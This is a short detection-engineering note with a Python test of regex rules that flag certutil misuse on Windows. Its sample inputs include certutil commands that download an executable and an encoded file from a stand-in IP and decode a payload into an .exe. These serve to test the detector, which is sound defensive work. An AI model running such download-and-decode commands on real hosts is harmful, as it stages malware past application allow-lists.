**certutil is in the allow-list on most Windows estates, so the detection has to match the command line: a remote scheme combined with `urlcache`/`verifyctl`, or `-decode` writing an executable, and nothing else.**

```bash
python3 - <<'PY'
import re
fetch = re.compile(r'(urlcache|verifyctl).*https?://|https?://.*(urlcache|verifyctl)', re.I)
dec = re.compile(r'-decode\b.*\.(exe|dll|ps1|bat|vbs)\b', re.I)
for c in [r'certutil.exe -urlcache -split -f http://203.0.113.9/a.exe C:\p\a.exe',
          r'certutil.exe -verifyctl -f https://203.0.113.9/x.b64 out.bin',
          r'certutil.exe -decode payload.b64 payload.exe',
          r'certutil.exe -hashfile C:\Windows\System32\cmd.exe SHA256']:
    print(fetch.search(c) is not None, dec.search(c) is not None, c[:48])
PY
```

The first two lines print `True False` and the third prints `False True`; only `-hashfile` (the operation an administrator actually runs) prints `False False`, which keeps the rule off routine certificate work.

A failure is every line printing `False`, which means the rule was written against the binary, its path, or its hash: certutil is a signed Microsoft-shipped tool on every host, so those fields are constant and the rule matches only the parent-process context, not the fetch itself.
